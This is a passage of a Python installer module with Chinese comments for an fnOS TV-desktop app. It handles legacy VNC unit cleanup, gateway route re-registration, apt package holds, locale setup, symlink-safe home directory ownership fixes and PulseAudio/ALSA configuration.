            continue
        names.append(name)
    return names


def purge_legacy_optional():
    """删掉 1.11 及更早版本留下的可选组件包。

    升级安装不会自动清，留着只会白占空间、多几个开机服务入口。清理失败不
    影响桌面本身可用，所以永远返回 True，只把结果写进日志。
    """
    doomed = []
    for pkg in LEGACY_OPTIONAL_PKGS:
        if not dpkg_state_installed(pkg):
            continue
        foreign = _pkg_foreign_dependents(pkg)
        if foreign:
            log("保留 %s：仍被 %s 依赖" % (pkg, "、".join(foreign[:3])))
            continue
        doomed.append(pkg)
    if not doomed:
        log("没有需要清理的旧版可选组件。")
        return True
    log("清理旧版可选组件：%s" % " ".join(doomed))
    rc, out = run(["apt-get", "purge", "-y"] + doomed, timeout=900)
    if rc != 0:
        log("旧版组件清理未完全成功（rc=%d）：%s" % (rc, out.strip()[-300:]))
        return True
    log("旧版可选组件已清理。")
    return True


# ---------------------------------------------------------------- 遗留远程桌面
# 1.11 及更早版本为了「在电视上远程看桌面」写过三个 systemd 单元：x11vnc、
# noVNC 的 websockify 看门狗，还有一个每 5 分钟强行开屏的 vnc-keepawake。
# 包可以 purge，单元不会——它们留在 /etc/systemd/system 里，开机照样 enable。
#
# 真机（laomi 2026-12-08）症状：电视几秒亮一下又黑、一直闪。查下来是
# x11vnc.service 每 3 秒重启一次（二进制早被精简版卸了，ExecStart 直接
# 203/EXEC），而它的 ExecStartPre 里写着 `xset dpms force on`——启动器刚按
# 空闲关掉的屏，3 秒后又被人点亮，于是「关一次、亮一次」无限循环。
LEGACY_UNIT_DIR = "/etc/systemd/system"
# 单元文件名 -> 判定内容必须含的片段（None 表示按二进制是否还在判断）
LEGACY_VNC_UNITS = {
    "x11vnc.service": None,
    "vnc-keepawake.service": "Keep VNC display awake",
    "vnc-keepawake.timer": "Periodic display keepawake",
    "novnc.service": "websockify bridge on 6080",
}
LEGACY_NOVNC_BRIDGE = "/usr/local/bin/novnc-bridge.sh"
# x11vnc 的服务单元里，凡是「按 :0 屏幕共享」的都可能是旧版留下的；要区分
# 系统自带那份，只看它的依赖 drop-in 是不是本应用写的。
LEGACY_VNC_DROPINS = ("awake.conf", "fnos-tv.conf")


def _legacy_unit_is_ours(name, body):
    """这份单元是不是本应用历史上写的（决定敢不敢删）。"""
    if name == "x11vnc.service":
        # 二进制不在了却还有个 enabled 的单元 → 只剩「每 3 秒失败重启一次、
        # 每次顺手点亮屏幕」这一个作用，删掉是唯一正确的处理。
        if not os.path.exists("/usr/bin/x11vnc") and not os.path.exists("/usr/sbin/x11vnc"):
            return True
        dropin_dir = os.path.join(LEGACY_UNIT_DIR, name + ".d")
        for drop in LEGACY_VNC_DROPINS:
            if os.path.exists(os.path.join(dropin_dir, drop)):
                return True
        return False
    marker = LEGACY_VNC_UNITS[name]
    return bool(marker) and marker in body


def purge_legacy_remote_units():
    """拔掉旧版远程桌面留下的 systemd 单元。

    必须真的 disable：只删文件时 /etc/systemd/system/*.target.wants 里的软链
    还在，下次开机 systemd 找不到单元会一直报错、也说不清是谁留下的。
    """
    removed = []
    for name in LEGACY_VNC_UNITS:
        path = os.path.join(LEGACY_UNIT_DIR, name)
        body = ""
        try:
            with open(path, encoding="utf-8") as fh:
                body = fh.read()
        except OSError:
            body = ""
        if not body or not _legacy_unit_is_ours(name, body):
            continue
        # 计时器要单独 disable：disable 服务不会停它的 timer
        run(["systemctl", "disable", "--now", name], timeout=60)
        try:
            os.unlink(path)
        except OSError as exc:
            log("清理遗留单元 %s 失败：%r" % (name, exc))
            continue
        dropin_dir = os.path.join(LEGACY_UNIT_DIR, name + ".d")
        if os.path.isdir(dropin_dir):
            shutil.rmtree(dropin_dir, ignore_errors=True)
        removed.append(name)
    if os.path.exists(LEGACY_NOVNC_BRIDGE):
        try:
            os.unlink(LEGACY_NOVNC_BRIDGE)
            removed.append(os.path.basename(LEGACY_NOVNC_BRIDGE))
        except OSError as exc:
            log("清理 %s 失败：%r" % (LEGACY_NOVNC_BRIDGE, exc))
    if not removed:
        log("没有需要清理的旧版远程桌面服务。")
        return True
    run(["systemctl", "daemon-reload"], timeout=60)
    run(["systemctl", "reset-failed"], timeout=60)
    log("已清理旧版远程桌面服务：%s" % "、".join(removed))
    return True


# 统一网关（trim_http_cgi）把 /app/fnos-desktop 反代到本应用的 app.sock。
# 它的入口表不在磁盘上：应用中心停应用时它会当场摘掉这条上游（日志里
# "upstream remove [/app/fnos-desktop]"），而装回来时它不一定会立刻收到
# sac 的推送 —— 实测装完这一路能空十几分钟，这期间从手机 App / Web UI 点
# 「飞牛TV桌面」拿到的是网关那句 9 字节的 "Not Found"，局域网 18620 却
# 完全正常，很难想到是网关还没注册。所以装完自己核一遍，缺了就重启它
# （重启只是让它按数据库重新读一遍，1~2 秒，已注册的机器不会走到这一步）。
GATEWAY_UNIT = "trim_http_cgi"
GATEWAY_PREFIX = "/app/fnos-desktop"


def _gateway_upstream_state():
    """从网关自己的日志读这条上游的当前状态：registered / missing / unknown。"""
    rc, out = run(["journalctl", "-u", GATEWAY_UNIT, "--no-pager", "-n", "300", "-o", "cat"],
                  timeout=30)
    if rc != 0 or not out:
        return "unknown"
    state = "unknown"
    for line in out.splitlines():
        if "[" + GATEWAY_PREFIX + "]" not in line:
            continue
        if "upstream register" in line:
            state = "registered"
        elif "upstream remove" in line:
            state = "missing"
    return state


APP_REKICK_UNIT = "fnos-tv-gwfix"
APP_REKICK_STAMP = os.path.join(PKGVAR, "gateway-rekick.ts")


def _schedule_app_rekick(delay=20, cooldown=900):
    """安排一次「先停后起」本应用，让 sac 重新推一次 upstream register。

    为什么不是重启网关：实测 kankan 2026-12-09 上重启 trim_http_cgi 不产生
    register 事件（日志里最后一条还是 remove，网关里依旧没有这条路由）；
    对一个 running 的应用只发 start 也是 no-op（"is already started"）；
    只有 stop + start 会真的注册回来（20:33:18 那条 register 就是这么来的）。
    这个动作会停掉面板本身，所以必须交给独立的 systemd 瞬时单元去做 ——
    它不在本应用的 cgroup 里，面板被停掉不会把它一起带走。
    """
    try:
        now = time.time()
        last = None
        try:
            with open(APP_REKICK_STAMP, encoding="utf-8") as fh:
                last = float(fh.read().strip())
        except (OSError, ValueError):
            pass
        if last is not None and now - last < cooldown:
            log("网关路由仍缺，但 %d 秒内刚重拉过应用，先等 sac 自己补"
                % cooldown)
            return False
        os.makedirs(os.path.dirname(APP_REKICK_STAMP), exist_ok=True)
        with open(APP_REKICK_STAMP, "w", encoding="utf-8") as fh:
            fh.write("%.0f" % now)
        if am_root():
            rc, out = run(["systemd-run", "--unit", APP_REKICK_UNIT,
                           "--description", "fnos-tv 网关路由重注册",
                           "--collect", "/bin/sh", "-c",
                           "sleep %d; appcenter-cli stop fnos-desktop; sleep 2; "
                           "appcenter-cli start fnos-desktop" % delay], timeout=30)
        else:
            rc, out = helper("rekick", timeout=30)
        log("网关路由缺失：已安排 %d 秒后停/起本应用让 sac 重新注册（rc=%s %s）"
            % (delay, rc, (out or "").strip()[:80]))
        return rc == 0
    except Exception as exc:                   # noqa: BLE001
        log("安排应用重拉失败：%r" % (exc,))
        return False


def _gateway_restart():
    """重启网关让它按数据库里的 entry 重新读一遍，返回是否读到注册。"""
    log("统一网关里没有 %s（应用中心停应用时摘掉了），重启网关让它重新注册" % GATEWAY_PREFIX)
    run(["systemctl", "restart", GATEWAY_UNIT], timeout=90)
    for _ in range(20):
        time.sleep(1.5)
        if _gateway_upstream_state() == "registered":
            return True
    return False


def ensure_gateway_upstream(settle=12, tries=2):
    """装完之后确认统一网关里确实有这条上游，缺了就重启网关重新注册。

    只看一眼不够。摘上游的动作是异步的：真机实测 20:04:32 装完已经
    upstream register，20:04:42 才补来一条 upstream remove（卸载那一侧的
    队列晚到十秒），于是当次核对读到 registered 就放过去了，两分钟后手机
    App 点开只有一句 Not Found。所以这里留一个沉降窗口（settle 秒，每 2 秒
    复核一次），窗口内最后一条是 remove 就重启，最多重试 tries 次。
    """
    state = _gateway_upstream_state()
    if state == "unknown":
        log("网关注册状态读不到（journalctl 无输出），跳过核对")
        return True
    rounds = max(1, int(settle // 2))
    restarted = 0
    for i in range(rounds):
        if state == "missing" and tries > 0:
            tries -= 1
            state = "registered" if _gateway_restart() else "missing"
            if state == "missing":
                break
            restarted += 1
            log("统一网关已重新注册 %s（第 %d 次重启）" % (GATEWAY_PREFIX, restarted))
        if i + 1 < rounds:
            time.sleep(2)
            state = _gateway_upstream_state()
    if state == "registered":
        log("统一网关已注册 %s" % GATEWAY_PREFIX)
        return True
    log("统一网关仍未注册 %s，手机 App 里点开会是 Not Found；"
        "局域网 http://<NAS>:%d/ 仍可用" % (GATEWAY_PREFIX, C_PORTS.PANEL))
    _schedule_app_rekick()
    return True


def _path_owner(path):
    """某个文件路径现在归哪个包所有（dpkg -S），不属于任何包返回空。"""
    rc, out = run(["dpkg", "-S", path], timeout=20)
    if rc != 0 or not out.strip():
        return ""
    return out.split(":", 1)[0].strip()


def find_file_conflicts(packages):
    """找出「入口文件已经被别的包占着」的包。

    真机铁证（laomi 2026-12-06 19:56）：apt 装 pulseaudio 时把 Debian 的
    ffmpeg 5.1.8 一并列为升级项（因为它要和已经升到 5.1.9 的 libavutil57
    对齐），而 /usr/bin/ffmpeg 早就属于 fnOS 的 trim 包（指向
    /usr/trim/lib/mediasrv/ffmpeg）。dpkg 拒绝覆盖，整条事务回滚——
    pulseaudio 停在 iU、/etc/pulse/default.pa 没生成、没有声音服务。

    这里只看入口二进制即可命中最常见的这种冲突：Debian 包想往
    /usr/bin/<包名> 写文件，而该路径的所有者已经是另一个包。
    """
    hits = []
    for pkg in packages:
        if not pkg or not dpkg_state_installed(pkg):
            continue
        owner = _path_owner("/usr/bin/%s" % pkg)
        if owner and owner != pkg:
            hits.append((pkg, owner))
    return hits


# apt-mark hold 的记录文件。这两个名字以前只在「想钉住」的那个函数里用到，
# 定义却被删了：laomi 2026-12-09 21:28 装 2.5.10 时，步骤 6「安装 X 与登录
# 管理器」直接抛 name 'CONFLICT_HOLD_LIST' is not defined，整个安装中止——
# 表现就是 lightdm 压根没装上、开机自启关着、电视那头一片黑。
CONFLICT_STATE_DIR = "/var/lib/fnos-desktop/apt-holds"
CONFLICT_HOLD_LIST = os.path.join(CONFLICT_STATE_DIR, "holds.txt")


def hold_conflicts(packages=None):
    """把确认会被「trying to overwrite」卡死的包钉住（apt-mark hold）。

    为什么非 hold 不可：--no-upgrade 挡不住。apt 把 ffmpeg 的升级算成
    「修复 libav* 版本不一致的必需项」，即使传了 --no-upgrade 也照升不误；
    --no-install-recommends / --no-install-suggests / -o APT::Get::Upgrade=false
    实测全部无效。只有 apt-mark hold 能让同一事务的计划变成
    「0 upgraded, 1 newly installed」（laomi 实测）。
    """
    if packages is None:
        packages = (["ffmpeg"] + list(AUDIO_PKGS)
                    + list(BASE_PKGS) + list(DE_EXTRA_PKGS))
    hits = find_file_conflicts(packages)
    if not hits:
        return []
    os.makedirs(CONFLICT_STATE_DIR, exist_ok=True)
    held = set()
    try:
        with open(CONFLICT_HOLD_LIST, encoding="utf-8") as fh:
            held = {ln.strip() for ln in fh if ln.strip()}
    except OSError:
        pass
    held_now = set()
    for pkg, owner in hits:
        rc, out = run(["apt-mark", "hold", pkg], timeout=60)
        log("文件冲突：%s 想写 /usr/bin/%s，但它属于 %s。已钉住 %s（rc=%s）"
            % (pkg, pkg, owner, pkg, rc))
        if rc == 0:
            held_now.add(pkg)
    held |= held_now
    try:
        with open(CONFLICT_HOLD_LIST, "w", encoding="utf-8") as fh:
            fh.write("\n".join(sorted(held)) + "\n")
    except OSError:
        pass
    return sorted(held_now)


def release_stale_holds():
    """我们自己钉住的包，若冲突已消失（入口文件回到自己名下），就解除钉住。

    不这么做会留后遗症：fnOS 哪天不再占用 /usr/bin/ffmpeg，用户却被永久
    钉在一个旧版 ffmpeg 上，还查不到原因。
    """
    try:
        with open(CONFLICT_HOLD_LIST, encoding="utf-8") as fh:
            held = [ln.strip() for ln in fh if ln.strip()]
    except OSError:
        return []
    released = []
    keep = []
    for pkg in held:
        conflicts = find_file_conflicts([pkg])
        if conflicts:
            keep.append(pkg)
            continue
        rc, _ = run(["apt-mark", "unhold", pkg], timeout=60)
        if rc == 0:
            released.append(pkg)
            log("冲突已消失，解除钉住：%s" % pkg)
    if released:
        try:
            with open(CONFLICT_HOLD_LIST, "w", encoding="utf-8") as fh:
                fh.write("\n".join(keep) + ("\n" if keep else ""))
        except OSError:
            pass
    return released


def ensure_default_locale():
    """把 zh_CN.UTF-8 设为系统默认 locale。

    lightdm 的 PAM 配置会加载 /etc/default/locale，这是让图形会话拿到中文
    LANG 的唯一可靠途径；只生成 locale 而不写这个文件，桌面仍是英文。
    """
    want = {"LANG": "zh_CN.UTF-8", "LANGUAGE": "zh_CN:zh"}
    current = {}
    try:
        with open("/etc/default/locale", encoding="utf-8") as fh:
            for line in fh:
                line = line.strip()
                if not line or line.startswith("#") or "=" not in line:
                    continue
                key, val = line.split("=", 1)
                current[key.strip()] = val.strip()
    except OSError:
        pass
    if all(current.get(k) == v for k, v in want.items()):
        log("系统默认语言已是简体中文。")
        return
    rc, out = run(["update-locale", "LANG=zh_CN.UTF-8", "LANGUAGE=zh_CN:zh"],
                  timeout=60)
    log("update-locale rc=%s" % rc)
    if rc != 0:
        log(out[-800:])


def ensure_locale():
    log("配置简体中文 locale ...")
    generated = False
    try:
        out = run(["locale", "-a"], timeout=30)[1]
    except Exception:
        out = ""
    if "zh_CN.utf8" in out or "zh_CN.UTF-8" in out:
        log("zh_CN.UTF-8 已生成。")
        generated = True
    else:
        try:
            with open("/etc/locale.gen", encoding="utf-8") as fh:
                body = fh.read()
        except OSError:
            body = ""
        if body:
            if "# zh_CN.UTF-8 UTF-8" in body:
                atomic_write("/etc/locale.gen",
                             body.replace("# zh_CN.UTF-8 UTF-8", "zh_CN.UTF-8 UTF-8"))
            elif "zh_CN.UTF-8 UTF-8" not in body:
                atomic_write("/etc/locale.gen", body.rstrip("\n") + "\nzh_CN.UTF-8 UTF-8\n")
            rc, out = run(["locale-gen", "zh_CN.UTF-8"], timeout=600)
            log("locale-gen rc=%s" % rc)
            if rc != 0:
                log(out[-800:])
            generated = rc == 0
    if generated:
        ensure_default_locale()


def user_home_writable(user):
    """家目录是否归该用户所有且本人可写（图形登录的硬前提）。"""
    home = user_home(user)
    if not home or not os.path.isdir(home):
        return False
    try:
        pw = pwd.getpwnam(user)
    except KeyError:
        return False
    st = os.stat(home)
    return st.st_uid == pw.pw_uid and bool(st.st_mode & 0o200)


def ensure_user_home(user):
    """确保登录用户的家目录归该用户本人所有。

    这是图形登录的**硬前提**，不是可选项：lightdm 启动会话时要在用户家目录里
    写 ~/.Xauthority 才能给会话授权 X 显示。家目录若是 root 所有，用户建不了
    这个文件，lightdm 日志里就是
        Error writing X authority: Failed to open X authority ~/.Xauthority:
        Permission denied
    会话随即在 1 秒内死掉，用户看到的是「登录 → 黑屏一下 → 弹回登录界面」的
    死循环，且没有任何提示，极难自查。

    这里只修正家目录**本身**的属主，不做递归，避免动到用户数据。

    永远返回 True：家目录问题不允许中断安装，否则用户会因此拿不到输入法、
    浏览器等毫不相干的功能。修不了的情况一律记录日志，并由面板 home_ok
    字段持续告警。
    """
    home = user_home(user)
    try:
        pw = pwd.getpwnam(user)
    except KeyError:
        log("取不到用户 %s 的账号信息，跳过家目录检查" % user)
        return True
    if not home:
        log("用户 %s 没有家目录记录，跳过家目录检查" % user)
        return True
    if not os.path.isdir(home):
        # 全新系统上 fnOS 建号可能不建家目录。此前只记日志跳过，导致家目录
        # 始终缺��或归 root，用户永远无法写入 ~/.Xauthority 而登录失败。
        # 这里主动创建并直接设好属主，避免再走到「创建后归 root」的死路。
        log("家目录 %s 不存在，正在为 %s 创建 ..." % (home, user))
        try:
            os.makedirs(home, 0o755, exist_ok=True)
            os.chown(home, pw.pw_uid, -1)
        except OSError as exc:
            log("创建家目录失败：%s" % exc)
            return True
        log("已创建家目录 %s 并设置属主为 %s" % (home, user))
    if user_home_writable(user):
        return True
    # 家目录本身被做成链接就不碰：/home 是 root 的，正常用户改不了这一层，
    # 真出现链接说明系统布局特殊或被改过，跟随它去 chown 正是 F-01 那条路。
    try:
        if stat.S_ISLNK(os.lstat(home).st_mode):
            log("家目录 %s 是符号链接，跳过属主修正（不跟随链接）" % home)
            return True
    except OSError:
        pass
    st = os.stat(home)
    log("家目录 %s 属主异常（uid=%d，应为 %s 的 uid=%d），"
        "会导致图形登录无法写入 ~/.Xauthority 而登录失败，正在修正（不递归）..."
        % (home, st.st_uid, user, pw.pw_uid))
    try:
        os.chown(home, pw.pw_uid, -1)
    except OSError as exc:
        # 修不了就如实记录并让面板告警，但绝不让整个安装失败：
        # 家目录问题不该让用户拿不到输入法、浏览器这些无关的功能。
        log("修正家目录属主失败：%s（图形登录可能失败，请手工执行 "
            "chown %s %s）" % (exc, user, home))
        return True
    if not user_home_writable(user):
        log("修正后家目录 %s 仍不可由 %s 写入，请检查 ACL 或磁盘权限" % (home, user))
        return True
    log("已修正家目录属主为 %s，图形登录可正常进行。" % user)
    return True


# 桌面会话必需、且会被本应用以 root 身份间接创建的目录。
# 只修家目录本身是不够的：实测家目录属主正常时，~/.config 仍可能是 root
# 所有（本应用以 root 运行、以该用户身份写入配置时就会留下这种目录）。
# 后果很隐蔽——xfconfd 报
#   Unable to start backend "xfce-perchannel-xml": Unable to create
#   configuration directory "(null)"
#   Xfconfd failed to start: No backends could be started
# 然后退出 1，xfce4-session 拿不到配置，面板/窗口管理器/桌面全部起不来，
# 而家目录权限检查却是「正常」的。属主错误必须逐层修到这些目录上。
USER_XDG_DIRS = (".config", ".cache", ".local", ".local/share", ".local/state",
                 ".config/xfce4")


def ensure_user_xdg_dirs(user):
    """确保用户家目录下的 XDG 基础目录存在且归该用户所有。

    审计 2026-12-09（F-01）：旧实现用 isdir/stat/chown/chmod，全部跟随
    符号链接。桌面用户把 ~/.config 换成指向 /etc 的链接，root 就会把 /etc
    的属主改给他、权限 755 —— 本地提权原语。安装、升级（upgrade_callback
    无条件重跑安装）都会触发。
    现在逐级 O_NOFOLLOW 打开，遇到链接只告警跳过，属主/权限用 fchown/fchmod
    作用在已打开的 fd 上。
    """
    home = user_home(user)
    if not home:
        return True
    try:
        pw = pwd.getpwnam(user)
    except KeyError:
        return True
    if not safe_paths.is_plain_dir(home):
        # 家目录本身是链接（或不存在）：交给 ensure_user_home 处理，
        # 这里绝不去解析用户可控的链接。
        log("家目录 %s 不是普通目录，跳过 XDG 目录修正" % home)
        return True
    fixed = []
    for rel in USER_XDG_DIRS:
        path = os.path.join(home, rel)
        # 已经被做成链接的目录：只跳过，不去跟；日志留痕方便排查
        try:
            st = os.lstat(path)
        except OSError:
            st = None
        if st is not None and stat.S_ISLNK(st.st_mode):
            log("XDG 目录 %s 是符号链接，已跳过（可能是被替换的提权尝试）" % path)
            continue
        before = st.st_uid if st is not None else None
        try:
            safe_paths.ensure_dir(path, mode=0o755, uid=pw.pw_uid, gid=pw.pw_gid,
                                  fix_existing=True, log=log)
        except safe_paths.UnsafePath as exc:
            log("XDG 目录 %s 路径不安全，已跳过：%s" % (path, exc))
            continue
        except OSError as exc:
            log("修正用户目录 %s 失败：%s" % (path, exc))
            continue
        try:
            after = os.lstat(path).st_uid
        except OSError:
            continue
        if before is not None and before != after:
            fixed.append(rel)
    if fixed:
        log("已修正归属错误的用户目录：%s（属主 root 会导致桌面组件无法启动）"
            % " ".join(fixed))
    return True


def ensure_xdg_env():
    """补齐 XDG 基础环境变量。

    fnOS 的 /etc/environment 与 pam_env.conf 默认都是空的，没有提供
    XDG_CONFIG_DIRS / XDG_DATA_DIRS。Xsession 链路里也没有任何脚本设置它们。
    后果是 xfce4-session 找不到 /etc/xdg/xfce4/ 下的会话定义，登录时报
        未能载入安全会话 / 未能确定安全会话名称
    直接退出，而 /usr/share/xsessions/xfce.desktop 明明存在，极难定位。

    这里写入 /etc/profile.d/ 供登录 shell 使用，同时直接写 /etc/environment
    供 PAM（pam_env readenv=1）读取——lightdm 会话走的是 PAM 那条路径。
    """
    defaults = [
        ("XDG_CONFIG_DIRS", "/etc/xdg"),
        ("XDG_DATA_DIRS", "/usr/local/share:/usr/share"),
        ("XDG_CACHE_DIRS", "/var/cache"),
    ]
    changed = []

    # 1) /etc/environment —— lightdm 会话经 pam_env readenv=1 读取它
    env_path = "/etc/environment"
    try:
        with open(env_path, encoding="utf-8") as fh:
            lines = fh.read().splitlines()
    except OSError:
        lines = []
    existing = {}
    order = []
    for line in lines:
        s = line.strip()
        if s and not s.startswith("#") and "=" in s:
            k = s.split("=", 1)[0].strip()
            existing[k] = s
            order.append(k)
    for key, val in defaults:
        if existing.get(key, "").split("=", 1)[-1].strip() != val:
            existing[key] = "%s=%s" % (key, val)
            if key not in order:
                order.append(key)
            changed.append(key)
    if changed:
        body = "\n".join(existing[k] for k in order) + "\n"
        atomic_write(env_path, body, mode=0o644)
        log("已补写 /etc/environment：%s" % "、".join(changed))

    # 2) /etc/profile.d/ —— 覆盖 ssh / 登录 shell 等不经 PAM 的场景
    atomic_write(XDG_PROFILE,
                 "#!/bin/sh\n# 由 fnos-desktop 生成：补齐 fnOS 缺失的 XDG 基础变量\n"
                 + "".join("export %s=%s\n" % (k, v) for k, v in defaults))
    return True


# TV 桌面用的会话脚本：与 ensure_user_files 生成的内容一致，
# 但不含任何 fcitx/输入法内容（遥控器用启动器自带虚拟键盘）。
# TV 桌面会话环境脚本（ensure_user_files 写进 ~/.xsessionrc）。
TV_XSESSIONRC = (
    '# 由 fnos-desktop 生成：电视桌面会话环境\n'
    'export LANG=zh_CN.UTF-8\n'
    'export LANGUAGE=zh_CN:zh\n'
    'export XDG_CONFIG_DIRS="${XDG_CONFIG_DIRS:-/etc/xdg}"\n'
    'export XDG_DATA_DIRS="${XDG_DATA_DIRS:-/usr/local/share:/usr/share}"\n'
    'export XDG_CACHE_DIRS="${XDG_CACHE_DIRS:-/var/cache}"\n'
    'export XDG_CONFIG_HOME="${XDG_CONFIG_HOME:-$HOME/.config}"\n'
    'export XDG_DATA_HOME="${XDG_DATA_HOME:-$HOME/.local/share}"\n'
    'export XDG_STATE_HOME="${XDG_STATE_HOME:-$HOME/.local/state}"\n'
    'export XDG_CACHE_HOME="${XDG_CACHE_HOME:-$HOME/.cache}"\n'
    'if [ -z "${XDG_RUNTIME_DIR:-}" ] && [ -d "/run/user/$(id -u)" ]; then\n'
    '  export XDG_RUNTIME_DIR="/run/user/$(id -u)"\n'
    'fi\n'
    '# 声音服务器：fnOS 的 pulseaudio.socket 激活不可靠，会话里显式拉起\n'
    'if [ -x /usr/bin/pulseaudio ] && ! pgrep -u "$(id -u)" -x pulseaudio >/dev/null 2>&1; then\n'
    '  ( setsid /usr/bin/pulseaudio --daemonize=yes --exit-idle-time=-1 --disallow-exit >/dev/null 2>&1 & )\n'
    'fi\n')


def ensure_user_files(user):
    """写 TV 会话的环境变量（不启用输入法）。

    关键：Debian lightdm 的 Xsession 只读 ~/.xsessionrc（见 /etc/X11/Xsession
    与 Xsession.d/40x11-common_xsessionrc），不读 ~/.xprofile（那是 GDM 的约定）。
    文件由本应用托管，每次安装都覆盖成最新内容，升级才能把新配置带进已有机器。
    """
    home = user_home(user)
    if not home or not os.path.isdir(home):
        log("用户主目录不存在，跳过：%s" % user)
        return False
    try:
        owner = pwd.getpwnam(user).pw_uid
    except KeyError:
        return False
    xsessionrc = os.path.join(home, ".xsessionrc")
    atomic_write(xsessionrc, TV_XSESSIONRC, mode=0o644)
    try:
        os.chown(xsessionrc, owner, -1)
    except OSError:
        pass
    # im-config（/etc/X11/Xsession.d/70im-config_launch）按 ~/.xinputrc 决定
    # 是否拉起输入法；run_im none 才是官方「不启用」的写法，否则系统级
    # fcitx 自启仍会生效。
    xinputrc = os.path.join(home, ".xinputrc")
    atomic_write(xinputrc,
                 "# 由 fnos-desktop 生成：电视桌面不启用输入法\nrun_im none\n",
                 mode=0o644)
    try:
        os.chown(xinputrc, owner, -1)
    except OSError:
        pass
    log("已写入用户桌面环境变量：%s" % user)
    # 必须显式返回：cmd_user_files 用它的返回值拼 {"ok": ...}，早先这里漏了
    # return，None 恒为假 → helper 每次都 rc=1「失败」，而其实文件已写好。
    return True


def ensure_root_audio_quiet():
    """root 名下绝不该有 PulseAudio，有就收掉。

    它只可能来自「以 root 跑了一个 pulse 客户端」——手工 `pactl`、调试用的
    探针脚本。一旦起来就会去抢声卡：会话用户那条 daemon 于是建不出 HDMI
    sink，默认输出落到平台蜂鸣器上，整台电视静音（真机 2026-12-10，就是拿
    root 起了一次启动器，`restart_audio_server()` 顺手把用户那条打死了）。

    两件事一起做：① 关掉 root 的 autospawn，以后不会再被「随手一个 pactl」
    带出来；② 已经在跑的直接收掉，把声卡还给会话用户。用户自己的会话入口
    是显式 `setsid pulseaudio` 起的，不依赖 autospawn，不受影响。
    """
    try:
        path = "/root/.config/pulse"
        if not os.path.isdir(path):
            os.makedirs(path, exist_ok=True)
        conf = os.path.join(path, "client.conf")
        want = "# 由 fnos-desktop 生成：root 下不自动拉起 PulseAudio（会抢声卡）\nautospawn = no\n"
        old = ""
        try:
            with open(conf, "r", encoding="utf-8") as f:
                old = f.read()
        except OSError:
            pass
        if old != want:
            with open(conf, "w", encoding="utf-8") as f:
                f.write(want)
            log("已写 %s（root 不再自动拉起声音服务器）" % conf)
    except OSError as e:
        log("写 root 的 pulse 客户端配置失败：%s" % e)
    killed = []
    try:
        out = subprocess.run(["pgrep", "-u", "0", "-x", "pulseaudio"],
                             capture_output=True, text=True, timeout=5).stdout
        for line in out.split():
            try:
                os.kill(int(line), signal.SIGTERM)
                killed.append(line)
            except OSError:
                pass
    except (OSError, subprocess.SubprocessError):
        pass
    if killed:
        log("收掉 root 名下的 PulseAudio（pid %s）：它会抢走声卡，导致电视没声音"
            % ", ".join(killed))
    return True


def ensure_audio(user):
    log("配置桌面声音 ...")
    if not apt_install(AUDIO_PKGS):
        return False
    ensure_root_audio_quiet()
    ensure_audio_group(user)
    helper = (
        "#!/bin/sh\n"
        "# 由 fnos-desktop 生成：登录桌面后选择可用的音频输出并解除静音\n"
        "sleep 3\n"
        "command -v pactl >/dev/null 2>&1 || exit 0\n"
        "# 等声音服务器就绪：pactl 起来之前查不到设备，下面的逻辑会整段跳过\n"
        "i=0\n"
        "while [ $i -lt 20 ]; do\n"
        "  [ -n \"$(pactl get-default-sink 2>/dev/null)\" ] && break\n"
        "  i=$((i+1)); sleep 1\n"
        "done\n"
        "# 先选设备。电视场景优先级：HDMI/DisplayPort（显示器自带喇叭）→\n"
        "# 任意输出。不写死具体 PCI 设备名，保证换机器也能匹配。\n"
        "cur=$(pactl get-default-sink 2>/dev/null)\n"
        "# 默认输出是主板蜂鸣器(pcspkr)时视为没选：它永远\"可用\"，会让下面的\n"
        "# 保持逻辑把声音永久锁在机箱小喇叭上，HDMI 一声也出不来。\n"
        "case \"$cur\" in *pcspkr*) cur=\"\";; esac\n"
        "if [ -z \"$cur\" ] || ! pactl list sinks 2>/dev/null | grep -q \"Name: $cur\"; then\n"
        "  for pref in 'alsa_output.*hdmi' 'alsa_output.*analog-stereo' \\\n"
        "             'alsa_output.*' 'bluez_output.*'; do\n"
        "    for dev in $(pactl list short sinks 2>/dev/null | awk '{print $2}'); do\n"
        "      case \"$dev\" in\n"
        "        $pref) pactl set-default-sink \"$dev\" 2>/dev/null; cur=\"$dev\";\n"
        "                 break 2;;\n"
        "      esac\n"
        "    done\n"
        "  done\n"
        "fi\n"
        "# 再解除静音。实测装好桌面后真实输出设备是 Mute: yes，底层 ALSA 的\n"
        "# Headphone/Speaker 同样是 [off] 0%（对应 -65.25dB），用户一点声都听不到。\n"
        "# 注意 pactl 输出的是「Mute: yes」，行首不是 yes，按 ^yes 匹配永不命中，\n"
        "# 这个判断曾经静默地什么都不做。\n"
        "#\n"
        "# 对**所有**输出设备解除静音，而不只是默认设备：接了显示器自带音响、\n"
        "# 又插了电脑音响的机器上，用户随时可能切到另一个输出；若只有默认那个\n"
        "# 被解除，切过去之后又是静音的，等于没修。板载蜂鸣器(pcspkr)除外，\n"
        "# 它不是用户会选的输出，动它没意义。\n"
        "# 音量只在被静音时才给一个可听的起始值，之后完全交给用户自己调。\n"
        "for dev in $(pactl list short sinks 2>/dev/null | awk '{print $2}'); do\n"
        "  case \"$dev\" in\n"
        "    *pcspkr*) continue;;\n"
        "  esac\n"
        "  if LC_ALL=C pactl get-sink-mute \"$dev\" 2>/dev/null | grep -q 'yes'; then\n"
        "    pactl set-sink-mute \"$dev\" 0 2>/dev/null\n"
        "    pactl set-sink-volume \"$dev\" 70%% >/dev/null 2>&1\n"
        "  fi\n"
        "done\n"
        "# 底层 ALSA 混音器。这是「插了音箱也一点声都没有」的最后一块拼图：\n"
        "# PulseAudio 只把音量映射到 Master，而实际的物理输出通道走的是\n"
        "# Speaker / Headphone 另一组控件，它不但不管，还会在启动时把它们归零。\n"
        "# 实测设好 Speaker/Headphone=70% on 后，一启动 pulseaudio 立刻变回 0% off，\n"
        "# Master 却正常——声卡驱动与混音器映射不匹配，不是静音开关的问题。\n"
        "# 只处理处于关闭或 0% 的播放类控件，不碰采集类，也不覆盖用户已调好的音量。\n"
        "if command -v amixer >/dev/null 2>&1; then\n"
        "  fix_mixer(){\n"
        "    for c in Master Speaker Headphone 'Line Out' PCM; do\n"
        "      st=$(amixer -c 0 get \"$c\" 2>/dev/null)\n"
        "      [ -n \"$st\" ] || continue\n"
        "      case \"$st\" in\n"
        "        *'[off]'*|*'Playback 0 '*)\n"
        "          amixer -c 0 set \"$c\" 70%% unmute >/dev/null 2>&1 \\\n"
        "            || amixer -c 0 set \"$c\" unmute >/dev/null 2>&1;;\n"
        "      esac\n"
